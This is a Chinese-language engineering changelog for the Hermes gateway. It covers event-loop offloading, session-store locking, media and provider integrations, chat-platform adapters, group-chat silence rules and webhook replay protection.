**配置的读取要"一个值一个读法"。** 同一个配置值如果被好几处代码各自读一遍，读法很容易打架。真实的例子：`mcp_servers.<name>.enabled`（某个 MCP 服务器是否启用）这个开关，曾经有四个解析器在分别读，读法还不一致——MCP 客户端把 `enabled: 0` 读成"开启"，工具集解析器和编辑器又是另一种读法。同一个配置，在不同环节得到相反的结论，排查起来非常折磨人。修复是把它们统一成一个共享读取器，让"这个开关开没开"全系统只有一处定义。这跟 profile 隔离是同一枚硬币的两面：**配置的值要隔离（各 profile 不串），配置的读法要统一（各处不打架）。**

**Team Gateway 上的聊天平台只剩共享机器人一个入口**（commit id: 179c90）。Hermes Cloud 的 Team Gateway 实例在网关启动时关闭所有直连消息适配器，Telegram、Discord、Slack 都经连接器的共享机器人进来；而频道设置页与桌面消息页还提供"扫码创建"和 bot token 设置，照着做完的是一个 relay 永远不会运行的机器人——用户完成设置、重启、机器人不应答。现在实例自己签发连接器的一次性 `/link <code>`（`gateway/relay/link.py:12`）：设置页把用户引到这个绑定流程，完成之前页面不再摆出两条注定无效的路。

**网关是单条事件循环伺候所有人，阻塞它就是阻塞每一个会话。** asyncio（Python 的异步框架）把所有请求处理复用在一条循环线程上：谁在处理器里做了慢速磁盘读写、或去等一把被工作线程持有的锁，排在后面的所有请求——别的会话、桌面端的 WebSocket（双向长连接协议）、后台面板——都得干等。代价真实发生过：Responses 存储（`/v1/responses` 接口的会话历史存取）的写入要把整条链式会话历史序列化成 JSON 再进 SQLite，长会话每次保存都卡住整个循环，有一台机器在逐出旧条目时被存活看门狗直接终止（commit id: f58662）；

一个幂等请求的准入查询去等存储锁，等的是别的会话持久化一整份响应的时间（commit id: 811701）。治理是成批的：存储的公开方法改经 `off_loop` 在工作线程上持锁运行，适配器断开时的存储关闭也照此（commit id: f58662、681a692b34）；回合执行器不再在循环上现开线程——`Thread.start()` 要等新线程拿到 GIL（Python 的全局解释器锁，同一时刻只有一个线程真正正在运行），线程多的机器上每次提交回合都顿一下，现在干完活的线程停泊 60 秒待命、下个提交直接把活递给它，重用的线程先按"新线程"的标准清空上下文与线程键状态（commit id: 1754e4）；

每个 profile 的 state.db 在启动时就离开循环打开（commit id: cedcf7）；后台面板的文件与系统状态路由、回合的显示设置与工具集解析、回合后的目标与控制快照、活跃会话租约的释放，全部挪出循环（commit id: 44a87e、e312452378、2977180c93、00b8340b9d）；恢复一个已经活着的本地会话不再等 SessionStore 锁——它此前只为把路由指向自己就去抢别的回合正持有的锁，是停顿采样器里排第一的每回合停顿源（commit id: fee7cf）。这条线还在继续（2026-11-01 合并）。owner 作用域的构建挪进工作线程（commit id: 8e13a8，`gateway/session_authorities.py:296-313`）：客户端的每个 RPC 都要进它所属档案的作用域（读该档案的 `.env`、config.yaml 与终端策略），而经典的 CLI、Ink 与桌面端每个会话每 1-5 秒就轮询一次 `subagent.list` / `process.list`——作用域构建曾是多会话网关上 RPC 派发的最大单项开销；

现在档案文件在工作线程读好，循环线程上只设上下文变量。桌面端 WebSocket 的每帧 zlib 压缩改为只在该开的地方开（commit id: 1ae92c，`hermes_cli/web_server.py:1069-1071`、`web_server_lifecycle.py:588`）：回环绑定、没有公共入口、也不是 SSH 隔离后端时直接关掉——对本地客户端毫无收益，每帧压缩耗的全是循环线程；隧道后的对端（SSH 隔离、公共网关）保留压缩。工具执行后的控制卡重新发布也改了走法（同一提交，`gateway/local_viewer_events.py:174-184`）：发布照旧在循环上按序排队，但状态快照（三次 state.db 元数据读取）挪进工作线程——每个运行中会话的每个工具都读一遍，循环就被读满了。这条线的纪律只有一条：循环线程上只做调度，不做慢活。

回合媒体的收集也改了排队方式（commit id: b4b306、0e06a88c99）。已结算的回复先投递、回合媒体后收集，这个顺序把"每个会话一次收集"的等待去掉了——每个结算的媒体回合都发起自己的循环外历史扫描，而每个扫描整个期间占住一个工作线程和一个池化的读连接：长扫描运行时，结算的回合不断叠新的扫描，排在后面的结算写入与读者等线程或退回写连接。现在这些行排进每个档案一个的受跟踪收集器，一次收一条；回复仍先于任何收集发出，档案停止或退出服务时仍会等收集器收尾。后台面板（dashboard）的配置 schema 构建同样离开循环（commit id: eabe83）：GET /api/config/schema 在处理器里现算提供方选项 schema，包括用 ast 解析候选插件目录下每个 .py 文件——898 个字段的配置上这次调用冷启动 3.6 秒，期间循环的最大空档等于整个调用时长，WebSocket 与其他面板路由全部陪着停；现在挪进工作线程。

**SessionStore 的并发结构按职责重排。** 网关的会话路由索引（内存 `_entries` + sessions.json + state.db 双写）在多连接、多 profile、多 worker 并发下出现路由丢失与互相覆盖。锁结构拆开：`_lock` 只护内存索引；单条目持久化改用 32 条 striped locks（条带锁，按 key 哈希分摊到 32 把锁，不同条目的写入互不排队，`gateway/session.py:881`）；整索引保存走独立的 `_save_lock`；初始加载与回退调和另有 `_load_lock`，在 `_lock` 之前获取、绝不在 `_lock` 内部获取（`gateway/session.py:879`），加载路径的存储读写全部离开锁面（commit id: 0345795fe1c）；快速保存与整索引快照共享同一代数计数器，候选写低于最近整快照代数即重试（`gateway/session.py:884`），按 key 的持久化栅栏防止外部发布的路由被旧候选覆盖（`:891`）；冷加载与热读移出主锁，写 sessions.json 成功但 state.db 未达的缺口由延迟重试闭合。state.db 句柄恢复后的一次性调和也补上了（commit id: 1b7e940de4e）：state.db 暂时读不出来时的初始加载只有 sessions.json 一路，此前句柄恢复后两条来源的差距无人闭合，路由索引停在回退基线上；现在整索引清扫完成后对照回退基线调和一次，回退期间错过的路由补进来。配套两处：准入 FIFO 满时从每条准入路径唤醒空闲等待者（`gateway/session_authority.py:893`）；会话清单加有界 LRU 与 single-flight（同键并发请求合并为一次）缓存，Projects 只读操作从 SQLite 写者上移开（commit id: 2787ed6c90、e0e54f6a3f 等）。

**state.db 的长读有了旁路通道。** 一个长读（整表扫描、大导出）此前在可写的 state.db 上排队等写互斥，长时间占住写者。`persistence_assembly.open_long_read`（`persistence_assembly.py:289`）为一次长读在 SQLite 文件上开独立的只读连接：仅在共享持有者处于 WAL 模式且确实持着该文件时才走旁路（回滚日志模式下的共享锁会阻塞写者提交，直接回退共享句柄）；每个文件的旁路读槽按文件发放、槽满或打开失败一律回退并在 debug 日志记录，绝不把失败记成 store 初始化错误（`persistence/sqlite/long_read.py:21` 的 `side_reader`、`persistence/sqlite/_state/readpool.py:202` 的 `_PathReadBudget`；commit id: a68df31877、2c39c5a2c5 等）。

**网关退出有了最后期限。** 停机时残留的 worker 可能永远握住进程。teardown 完成后 `arm_post_teardown_exit`（`gateway/run_exit_backstop.py:42`）武装一层保底：宽限期内做最后的受限清理然后退出，超时直接 `os._exit`；API server 侧先排空在途工作与驱逐再关 store；遗留 worker 只告警不阻塞（`gateway/run_exit_backstop.py:96`；commit id: 5c2fee9c53、c3445ae7d3 等）。硬退出的 budget 里也容纳分离的 SQLite 写入（commit id: d64a09f5465）：退出等待把已交给后台线程的写算进 budget，落定前不走人。

**Scale-to-zero 的空闲判定跟着"还有谁在工作"走。** 托管部署上（Fly 机器）网关空闲时可以把自己挂起省钱（`gateway/scale_to_zero.py:1` 的模块注释：空闲决定、relay 的 `go_dormant()`、经本地 Fly API socket 自挂起，唤醒由平台按 wakeUrl 自动启动；默认空闲 2 分钟——真实工作总是阻塞挂起、恢复亚秒级，挂长了多付的是空闲内存的钱）。挂起判定此前的漏洞是只数自己进程里的工作（commit id: 88a0d5a3526、7a5694412bd）：脱离主进程的后端工作（还在干活的 detached worker）与跨进程的持久运行经网关主 store 的辅助方法读取、在挂起前一并核算，有活就不挂；回复还在投递途中时 relay 保持醒着，投递完成才算空闲（commit id: b5814b3c41d）。判定拿不准的方向是宁可少省一次钱：挂起发生在回合中途的代价远大于多开几分钟机器。

**JSON 类媒体工具的附件只认结构化字段**（commit id: fa881d、e6b179、249146、996f24、e2b08d、5dae2c）。`video_generate` 此前不在自动附加白名单里，生成出来的视频能否送达完全看模型自己复述路径；压缩重扫历史时的去重器也只认得 `image_generate` 的 JSON 字段，旧视频在每次回复后被重发（#46627 一类）。自动附加与历史去重现在共用一张声明式表（`gateway/run_media_append.py:21-51` 的 `_JSON_MEDIA_TOOL_PATH_FIELDS`，含 `video_generate`），并且对这些工具只读 `success` 为真时的结构化路径字段、完全跳过原始文本里的 `MEDIA:` 扫描——工具结果会回显用户的提示词，此前提示词里出现 `MEDIA:` 字样就能伪造或遮蔽附件，提示词里的路径还会被记进去重集、反过来抑制真正生成的文件。路径匹配允许含空格的目录名（`gateway/run_media_append.py` 的 `_JSON_MEDIA_PATH_RE` 用 `.+` 替代 `\S+`），远程 CDN 地址照常拒绝。存储层的密钥脱敏对整串内联媒体放行（`gateway/session_results.py:36` 的 `_INLINE_MEDIA` 只在 `data:<类型>;base64,<内容>` 整串匹配时原样保留）——照片的 base64 串里偶发的 `eyJ...` 子串此前被当成 JWT 打码，历史回放直接 400（#160176）。

**video_generate 的输入面随后按模型能力铺开。** reference_image_urls、reference_video_urls、reference_audio_urls（以参考图、参考视频或参考音频为底生成视频）、end_image_url 与 camera_motion（镜头运动）逐个进 schema——只在模型的 `capabilities()` 声明它时出现、带模型自己的数量上限，未声明或超限的输入被指名拒绝，不再静默丢弃（commit id: 455c25bd3e6）。FAL 路由把参考输入指到各 family 的 reference-to-video 端点；本地文件与 data: URL 经两个媒体工具共用的一个守卫上传器（commit id: c5f945f794d），验证过的媒体暂存在匿名临时盘、每个任务一次混合种类预检（commit id: 7d05b294213），上传前验证整个输入列表并嗅探视频内容（commit id: 35fcb87216a），混合批次里只有图片计入 inline budget（commit id: 5684874ab42）。目录与派发的规则随后统一：托管网关已在运行的 21 个 FAL 视频档可选（commit id: 992994a684c），新档标记 end frames 与 LTX 2.5 Pro 的镜头运动（commit id: eececbd9844）；`video_gen.model` 未设时按 `capabilities()` 派发 family（commit id: fd559f8b230），精确的 vendor/family 别名胜过共享端点词干、schema 与派发共享同一个优先级（commit id: b9c9f9d08a3、994cdded163），配置里写了未知 family 直接拒绝（commit id: b493f15bb88）。图像一侧 Nano Banana 3 进 FAL 目录、成本旋钮固定不许覆盖改（commit id: abfc66f271c、a1a668abfd8），省略 image_url 时参考图可以填满整个来源上限、超过上限的编辑被拒（commit id: e9865213364、3f167f31f2d）。

**研究报告与 office 导出成了产出面的一对。** grounded-citations（带引用的研究报告工具）此前整个 profile 一份引用记录表：两份报告交错编号、后来的 reset 擦掉早先报告的映射、并行写者只能手动协调。现在引用记录按报告隔离（commit id: b7e30e63bbd）：`--report DIR` 把引用记录与私有清单放进报告目录自己的 `.citations/`，`--worker` 给每个并行写者各自的片段，merge 按 URL 归一折叠并一次性重写各写者草稿的编号；ingest 记录每个来源是怎么读的（搜索摘要、截断页、整页、读取失败），verify 对从未完整读过的被引源告警；有争议的数字链接全部说法并保持开放，直到带理由解决；本地文件以读者可见的别名注册，receipt 列出读过什么、私有别名与公开 URL 分开、路径与秘密查询值脱敏；publish 验证草稿后原子写出一份可分享的文档，引用记录与清单不出报告目录（commit id: d0a4e79d270）。改写与脱敏的边界逐条立住：共享副本里公开链接保持完整、分隔符之后的路径才脱敏（commit id: 97815a93374），脱敏不吞引用标记（commit id: 83428a5b29d），本地链接目标、file: URI 与任意大小写的 scheme 都脱敏、粘连的引用保留（commit id: 04ef6e512bb），worker 引用的改写保持 fenced 代码完整（commit id: 15192cc8142），每条报告命令经进程持有的清单锁串行化、代数与改写记录的重置也在同一把锁下（commit id: 6edb395f708、6093636463b）。office 导出接在报告之后：一份引用报告导出成 Markdown、Word 与 PDF（commit id: 9948de7b0a0）；一张事实表构建简报、工作簿与幻灯（commit id: 062b62fab7f）——只从私有快照发布完整请求的格式（commit id: 7d1c6cda2ee），幻灯上引用的数字若已陈旧会带一枚可读的徽章（commit id: 46b4b8bdf0b）。

启动等待的期限也学会了看进展（commit id: 803504）。CPU 受限的宿主（10% 的 cgroup 配额、满载的 CI 机）上，冷启动的 `gateway run` 需要几秒钟 CPU、折算成墙钟要好几分钟，`ensure_gateway_runtime` 的固定 60 秒期限把每次冷启动的 `hermes -z` 都变成 "Gateway starting: deadline"。现在默认等待（没显式传超时）在启动方持续积累 CPU 时自动延长期限：每 15 秒窗口至少积累 0.1 秒 CPU 才算有进展、硬顶 300 秒（`hermes_cli/gateway_runtime_progress.py:25` 的 `MAX_ADAPTIVE_TIMEOUT`、`:28`、`:29`），控制探针在这种宿主上超时改重试；只采样本次调用正在等的那个启动（自己启动、加入或见到的 pending），卡死空转的 READY 网关照样 60 秒失败，原地不动（stopped、锁阻塞）的启动方也按原期限失败，显式 `--timeout` 仍是硬期限；macOS 的一次性 launchd 任务同步拿到展期后的期限。

客户端侧配套：自带 idle-exit 网关的客户端在 READY 之前于工作线程预导入 `/api/ws` 处理器（最多等 30 秒），attach 也改工作线程取——否则首个升级请求要在循环上付约 0.7 秒 CPU。systemd 的启动期限随后也学会了展期（commit id: f13740）：Type=notify 单元的 READY=1 要等每个次级 profile 的适配器逐个连完，默认 90 秒 TimeoutStartSec 会终止仍在推进的多 profile 启动（#137995）；现在每连接一个次级之前，把启动期限推过一次连接时限加 30 秒余量（`gateway/run_adapters.py:48` 的 `_SYSTEMD_BOOT_STEP_MARGIN_SECS`、`:205-215` 的 `_extend_systemd_boot_for`，经 `gateway/systemd_notify.py:31` 的 `extend_start_timeout` 发 EXTEND_TIMEOUT_USEC、`:1346` 的调用点），只有停止推进的启动才会被杀；watchdog 关闭或已过启动态时不动。

**图像可以直接画进终端了。** 模型产出的图表与工具的屏幕截图此前只能存成文件让人自己打开，现在经典 CLI 与 TUI 都能把图像直接画进终端（commit id: ab9dda、d4ac2edd5d 起的一组，约三十 处）。生效模式由 `agent/terminal_image.py:307` 的 `resolve_inline_mode` 统一判定，`auto` 按画布能力逐级选择：先试 kitty 图形协议（kitty、Ghostty 原生支持），再试 iTerm2 图像（iTerm2、WezTerm、Konsole——要求画布能预留空行、图像固定显示在这些行上；

经典 CLI 的滚动缓冲可以，Ink 每帧重排的 TUI 不行），都不可用就退到 half-block（用上半块与下半块两个字符拼出低分辨率色块的通用画法）。tmux 和 GNU screen 会吞掉前两种传输，auto 在它们那里停在 half-block；指定协议是显式选择——经典 CLI 会把传输包进 tmux 的 `allow-passthrough` 包装，TUI 与 GNU screen 直发。共享网关服务多个客户端时，网关自己的环境变量代表不了远端画布，远端 painter 自己的 auto 判定随连接上报。规模防线立在解码之前：预览按每个名义字符单元至多 2 物理像素传输（高分屏够锐利，也不把全分辨率照片塞进终端数据流）；

JPEG 草稿缩放后超过 4000 万像素的图拒绝解码（`terminal_image.py:304` 的 `_MAX_DECODE_PIXELS`——一张 169 MP 的 PNG 恰好躲开 Pillow 的解压炸弹保护，完整解码要数秒、超 1 GB 内存，而且发生在 CLI 的 agent 线程上）。图像缓存按工具调用记键、总量有界（commit id: 64a30e）；重放的滚动缓冲不重传图像（commit id: fcfd41）；CLI 与 TUI 画同一批图像文件（commit id: 17ba59），每个预览尺寸有独立的 kitty image id（commit id: 32a2c3），GNU screen 拿 half-block、tmux 里显式指定的 kitty 传输照常穿透（commit id: 4c910c）。

Gemini 提供方插件随后有了自己的传输（commit id: fbe921）：Interactions API——Google 推荐的新接口、新能力首发地。插件经 `ProviderProfile.create_client` 自带客户端，按模型把每个调用送往 Interactions 或 generateContent；`providers.gemini.gemini_api`（含每模型形式）取 `interactions` / `generate_content` / `auto`。无状态（store:false）下完整历史作为类型化 steps 发送，压缩、分叉与换模型的行为与 generateContent 一致；思考签名走既有槽位、以 thought steps 重放；流式的 step 事件、思考摘要折叠进 completion token、带内错误映射到 HTTP 等价码。随后 auto 规则变了（commit id: e4a0f8）：Gemini 3 及以上与 `gemini-*-latest` 别名默认走 Interactions（仅 AI Studio 主机）；Gemini 2.x 留在 generateContent（它靠 `thinkingBudget` 调思考，Interactions 没有这个字段），Vertex express 与代理主机同样留下。

实测确认无状态 Interactions 的隐式缓存命中与 generateContent 相同（两个 30K 提示的会话从第 2 回合起缓存 27.9K）。目录随之扩（commit id: 5d1435、df7147573d）：Gemini 4 Carbon、Gemini 4 Hydrogen 及其 xhigh 思考层级。两笔小修收尾（commit id: 577dce、61be8bf593）：finishReason 在工具调用认领 `tool_calls` 之前映射、Interactions 调用被截断结束时保留 length。fallback 的密钥也换了取法（commit id: e35bb1）：在客户端构建之前就从凭据池挑好 fallback 的 key。

Solstice（用户自己的 Gemini 订阅按用户配额登录的提供方插件，预发布状态、按名字登录后才可见）随后把推理整个搬到了无状态 Interactions API（commit id: 35ee31 起 14处）：每个请求发往 `v1beta/interactions:createPerUserQuota`、`store: false`——此前走 v1alpha 的 generateContentPerUserQuota，拿不到思考摘要、按请求的思考档位与带签名的思考步重放。Interactions 线格式经提供方发现加载（commit id: ae1257），流式辅助函数经发现的 gemini 插件取（commit id: 133753）；SolsticeClient 改为继承 gemini 插件的 GeminiClient、通过新增的钩子换接自己的路线，钩子默认值保持 gemini 提供方原样；单请求上限 65536 输出 token、从不存储也从不续写。模型清单缩小到该端点实际服务的 ID（它的 /models 对用户令牌返回 403，清单只能硬编码；配额按模型计，Flash-Lite 排在最后当备胎），每个模型各发自己的思考档位（commit id: a45d3b、d44fb03bb7——档位键按客户端发来的模型 ID 取）。思考配置经插件发布的 Gemini 辅助函数映射（commit id: 16fd05、2d74d9409d、dbb3088d82），effort 与标题摘要真正到达模型。旧凭据行里的 v1alpha 基地址在请求时替换版本段；已下线的保存模型照发为默认模型（commit id: 73123e）；对这种传输过旧的 gemini 线格式提前拒绝（commit id: 24b148）；httpx 的每调用零超时按原样透传（commit id: 7f9c43）。

Telegram 适配器的常量读取也改对了（commit id: aa0400、da753b1b2e、e75272d80e）：`python-telegram-bot` 是按需安装的，安装后只会重绑运行中的模块副本，任何从兄弟模块导入的 `ParseMode` 都会停在 `None`；现在发送草稿、vault-code 发送与卡片编辑都在调用时从 `telegram.constants` 读取，`ParseMode` 的导入移到"无 bot"守卫之后，依赖缺失时仍返回 `not_connected`（`plugins/platforms/telegram/telegram_flood_window.py:114`）。

晚加载插件的 group-99 处理器排在观察者之前，核心处理器编号从注册后的实时表取、再减去注册前已有的插件处理器（commit id: aeb5a0）。二级平台的凭证占用覆盖了"适配器已死但 teardown 未完成"的窗口（commit id: 23e3aa、bdc9bd8561、7c88e98f15）：仍在执行收尾的 bot 占用被标记保留、由收尾自己的 finally 释放，同 profile 的重新服务能连上，其他 profile 对同一 token 仍被拒绝；有失败前驱的二级平台重连同样执行占用检查，被别的 profile 占住时拒绝并标记 `duplicate_credential`（`gateway/run_adapters_recovery.py:140`、`:204`）。

适配器与配置的一致性随后补了一批（commit id: 0e2e48485f6、d432007030b、fd9eb214a16、af4baeb8d7f、52366edaed2、05b120c49a5）。配置把一个 bot 删掉时，它对消息平台的所有权记录随之清掉——此前一次活体调和停掉了 bot 却保留记录，该 profile 路由到的 home 的 cron 与排队投递一直等一个已不存在的适配器，直到网关重启；现在重扫收尾时，配置不再想要的、且不在运行、不在排队、不持认领的平台一律清记录。重连时新建的次级平台跟随后续的配置变化；启动的平台基线在读取配置之前取得；一次慢取消的重连让出时只做一次重扫；被移除 bot 的 profile 在它持有的认领释放后重扫；适配器构建所用的独立 .env 值带哈希记录，环境改了看得见。

**客户端可以自报身份与在线状态，只用于归属标注。** 连接的客户端能力里新增可选标签（名字、版本、种类），每个连接只发一次；合法标签存在连接上，畸形标签回答错误且不改变已有标签，不保存身份的传输直接忽略（commit id: fe6b7d，`tui_gateway/ws.py:158`）。在线状态按连接与会话在内存里记录"最后输入"：来源一是网关自己看到的输入，来源二是客户端上报的最后活动时间（附带判断依据与"能否提醒"），每源最多 16 个会话，上报是连接的完整陈述、未列出的会话记录被删除，"离开"清空全部（commit id: 33a8ba，`gateway/session_presence.py:29`、`:39`）。两个能力在运行时描述里声明，桌面与网页端各自在连接建立时补发一次；

连接声明的标签在服务端写进每一轮的输入表面，线路上没有这个字段、客户端自己发仍被视为非法（commit id: dcc20c、0357a14b76）。设计动机写在文档与注释里：通知插件需要判断"用户是不是正坐在能看到这条回复的客户端前"，才能决定手机要不要安静；判断必须由客户端自报，且不能成为任何权限依据。上报只在内存、随连接消失。判断错一次会让手机对没人看到的回复保持安静，所以规则是"只在确定时声明、一不确定就立即纠正"。这批能力随后修了一批边界：新上报整条替换而不是合并（commit id: 456141）；

触碰与应答的异常只记日志、不改变请求结果（commit id: 783bd3）；会话 id 长度限制到 256 字符（commit id: 091369）；连接换成另一个 profile 后丢弃旧上报（commit id: 24ccb7）；只有保留在线状态的传输才回答"支持上报"（commit id: fd9e40）；客户端标签不进入精确重试摘要，应用在发送与重试之间升级不会被判成冲突（commit id: 6dae08）。桌面侧的上报由主进程驱动节奏（锁屏、挂起、系统空闲时钟），渲染进程只判断"什么在视野里、该报给哪条连接"，设置页有一行只读说明这个窗口会告诉 Hermes 什么（commit id: a4e6c4、18dcf1472f、4e3fe5d70b）；

Linux 一律不采系统空闲时钟，因为它会被 Hermes 自己的保活活动重置，改回窗口内输入（commit id: 352b24）。

**连接自己也是在线状态的主体。** 此前 presence 只按会话记录（某个客户端正看着某个会话）；现在客户端经 `client.activity` 上报连接级的空闲秒数、时钟基准（系统级或页面级）与能否主动提醒，`active_clients()`（`gateway/session_presence.py:278`）汇总同 runner 全部 authority 的活跃传输、按传输身份去重，输出每条连接的名字、种类、空闲时长与提醒能力。能力协商新增 `client_activity_connection` 位（`tui_gateway/contracts/liveness.py:142`）：只支持按会话记录的旧后端会把空列表当撤回并抹掉输入记录，客户端只对答复了该位的连接发送连接级上报。桌面端用它实现整机 presence 与后台聊天未聚焦时的提醒（commit id: fc86719022、964099c3a1 等）。

### 群聊里什么时候可以不回话

网关服务着聊天平台，群聊里机器人有一条默认礼貌：只回"在跟我说"的消息（被 @、被回复、斜杠命令），其余保持沉默；已有的豁免走两条既有通道——系统机械消息，与明确判定无需回复的消息。这条礼貌最近多了一个可配置的例外（commit id: 33cf20 起的一组）：房间可以在配置的 `channel_overrides` 里声明 `allow_silence`（`gateway/config.py:384`），允许机器人对**没有指向它**的消息也保持沉默。这个例外带三道约束。

第一道：豁免是房间自己开的，而且只对**健康的回合**生效。`silence_allowed`（`gateway/response_filters.py:225-238`）在既有豁免之外，要求声明了 `allow_silence` 的房间只有在回合结果健康时才沉默——failed、partial、interrupted、error 任一为真，或 completed 为 False，都退回默认回复规则。"允许沉默"不能把"回合失败了没说话"也掩护过去。

第二道：读哪个档案的配置，以**服务中的档案**为准（`gateway/run_config_loaders.py:112-152`）：回合被路由到哪个 profile，就读那个 profile 的 config.yaml；主 profile 直接用网关自己伺服的那份配置（commit id: 78aa58），顶层平台块与嵌套 platforms 两种写法都读（commit id: 71981b）。查找失败不算错误——记一条日志、退回默认回复规则（`:146-151`），一次配置查询失败不该变成一条错误回复。

第三道：沉默要经得起崩溃恢复的对账。恢复流程看到"最后一轮没有回复"时，默认当作异常沉默、补发一条提醒——这是留给人的保底，故意沉默会被误伤。现在保持沉默的决定作为回执写进会话元数据，绑定活跃回合令牌与最后一条助手消息的时间戳（`gateway/run_turn_persistence.py:66-100`），恢复侧凭令牌与时间戳都对得上才认可这次沉默（`gateway/run_startup.py:848-856`）；回执写失败只记日志、线上投递保持沉默（commit id: 300718）。崩溃在任何一步发生，保底规则原样生效。

Telegram 平台侧也补齐了自己的"该不该回"判定（`plugins/platforms/telegram/telegram_context.py:57-82`）：群聊消息首次像 WhatsApp 一样算出 `group_reply_expected`——被 @、被回复、斜杠命令要回；回复的对象是未知作者，或是以聊天身份署名的帖子（关联频道的自动转发、匿名管理员，Telegram 用服务账号填充作者）时返回"不确定"、保留沉默保护（commit id: c419cf、61794f3f17、e97cdd16fe）；没有字幕的语音、音频文件（commit id: 5bb0e7）与视频圆片（video note，Telegram 的圆形短视频消息，（commit id: 840d10））同理——话在音频里，"带问号就要回"的规则读不到（`telegram_context.py:80-82`）。沉默是群聊机器人的礼貌，"该回没回"却是事故：豁免要房间自己开、回合要健康、决定要可对账，三样齐了沉默才站得住。

**WhatsApp 的身份别名解析跟随接收消息的桥**（commit id: 0dd5be、360c05、63ea46）。WhatsApp 把用户表示成一串 LID（LinkedIn-ID 风格的内部实例号）加手机号两层身份，映射表 `lid-mapping-*.json` 存在桥自己的会话目录里；多 profile 复用网关时，被路由的目标 profile 没有自己的会话目录，映射读取只看当前作用域的 home，白名单用户的 LID 映射不回手机号、被当成陌生人触发配对（#135139）。初版的修复把两个目录的映射文件取并集，评审否决了这个方案：两个目录对同一 LID 记了不同手机号时，两个号码都变成合法授权别名。现在的规则是单一目录：桥启动时把自己实际的会话目录注册进 `gateway/whatsapp_identity.py:24-47` 的注册表，别名解析永远只返回一个目录——优先查接收该消息的桥所属的 home，没有就按 launch home 与路由 home 的顺序取第一个已注册的。会话键生成、繁忙检查与中央鉴权统一改用"接收桥的 home"建键（`gateway/session_identity.py:96` 的 `receiving_bridge_home`），入口按手机号、路由轮次按 LID 的键分裂随之消失。

WhatsApp 桥的健康与重连各自补了判定（commit id: 13d065b107、10246fea6c、0f30988f2b、543082c703、fa24157f5e、9a46449ef7、24dc31bc32）。桥的会话健康此前只看连接状态：Signal 会话坏掉（无法解密入站消息）时 `/health` 仍报健康。现在成对（pairwise）解密单独统计——连续多条不同消息解密失败且期间无一成功才算 failing，一次成对解密成功即清除（群组 sender-key 解密不作数，`scripts/whatsapp-bridge/session_health.js:50`、`:76-83`）；适配器运行期没有健康轮询，每条消息响应都携带当前健康事件（`scripts/whatsapp-bridge/bridge.js:443-446`），丢失的响应由下一次轮询纠正。另一条线是 WhatsApp 抬高最低网页版构建号导致的 405 重连死循环：现在自动从 Baileys 与 web.whatsapp.com 两源解析最新构建，config.yaml 的 `whatsapp.web_version` 可以紧急钉住已知可用版本，405 时配对停止并退避。

**静默标记的识别容得下模型写出的小变形。** 判定"明确无需回复"的标记集合（`gateway/response_filters.py:20` 的 `LIVE_GATEWAY_SILENT_MARKERS`）此前按精确文本比对，模型漂移出的一个括号标签、不可见字符、代码围栏或首尾强调都会让它失效，机器人就把一段本该沉默的话发进群里。现在判定先做规范化再比较：去掉 Unicode 格式类字符（category `Cf`，零宽空格因此不再让 `[\u200bSILENT]` 逃过判定，`:56`）与方括号内侧空白（`:70`，正文中的空格不受影响），剥掉代码围栏（`:185` 的 `_strip_code_wrap`、`:199` 的 `_strip_leading_code_span`，以标记开头且跨行的片段按围栏代码块内容处理），再去掉边缘强调与大小写折叠；规范化之后整条回复若是单个括号 token 且与 `silent` 的编辑距离不超过 1（右括号可以缺失，`:217` 的 `_within_one_edit`），或者只是标记的未闭合截断（`[`、`[S`、`[SIL`），同样判为静默（`:231` 的 `_is_damaged_silent_marker`，（commit id: 483d2f）、6bf9269903、c1a4df060e、7c2020a87c）。形如 `[URGENT]`、`[SILVER]` 或 `[SLENCE] extra` 的回复仍会照常投递——容错只覆盖"整条回复就这么一个括号 token"的形状。自主通道（定时任务、webhook）走这套宽松判定，交互通道保持精确匹配。

**webhook 投递的重放身份从签名内容构造。** webhook 入站按投递 id 判重，而 id 来自请求头——攻击者捕获一条已签名的 webhook 请求后换一个新 id 头重发，就能让同一条消息跑两遍。现在重放身份按签名族从被认证的内容构造（`gateway/platforms/webhook.py:101` 的 `_SIGNED_DELIVERY_IDS`）：Standard Webhooks/Svix 用它签名覆盖的 message id，generic V2 用 `sha256(时间戳.正文)`（时间戳 600 秒内新鲜，去重 TTL 比它长），GitHub、Linear、GitLab 只对正文做 MAC、身份就是正文的摘要——头里的 id 永远只作参考（commit id: 9f7e79e1316、91bcd34c588）。升级换构建后的一处衔接：旧构建曾按 id 头键存回执，新构建对这批回执只把 id 头当一次性查找键用，查到就按原回执判重、查不到按新身份记（commit id: 801eb94691d、d9841227b33、17040bf062d、d640fc83bd6）；`hermes webhook test` 的默认测试正文各带唯一 id，测试自己不制造假重复（commit id: 5a79296eab8）。

**Slack 排队的 slash 命令有自己的私有车道。** 会话队列排空时运行的 slash 命令，回复此前落进频道公共车道：私人回复判定跟着上下文漂、重启恢复把它当公开会话恢复进频道、两个重叠发送共用同一个 response_url 配额。现在每条排队命令从提交那一刻起带自己的回复属主与私有判定（commit id: a218cb5c6de、72c992749e8），被重启打断的命令不恢复进频道、恢复流程把它判为私有（commit id: 77f6dd3bc7a、b2b5215991c）；同一 slash 调用的重叠发送各自预留 response_url 的 POST 份额（commit id: de5139e9afa、00783f17e01）。

slash 命令的权限键随后跟上折叠（commit id: 283fb476cd1、b6dea9fed1b）。/reload-mcp 与 /reload-skills 折叠进 `/reload mcp|skills` 之后，授权名单里仍写旧名的成员此前全部失灵——判定只认 reload，成员看到"/reload 在这里仅管理员可用"，拒绝文案还把已废弃的旧名列为可运行；现在每个折叠形式承认新旧两种键、互不越到对方的子命令，MCP 重载的确认记录被确认的 invocation、拒绝检查按同样的键——被授权 reload-mcp 的成员能应答自己打开的确认，答不了别人的。访问判定在记录拒绝前对全部准入键做一次决定，授权与缺失键的组合不再误记拒绝、拒绝也只记一次。/reload mcp 本身改走网关自己的处理器（commit id: a265c35d554）：此前 slash worker 只重载自己那份 MCP 连接，再从一张没见过新增服务器或变更 schema 的注册表重建活 agent——镜像路径删除，现在过同意门、按配置调和服务器、刷新每个活会话的工具清单；compute-host 上的重载请求带唯一 id、重叠重载不再相撞，always 放行同样在网关侧持久（commit id: 8de2c6f24c2）。

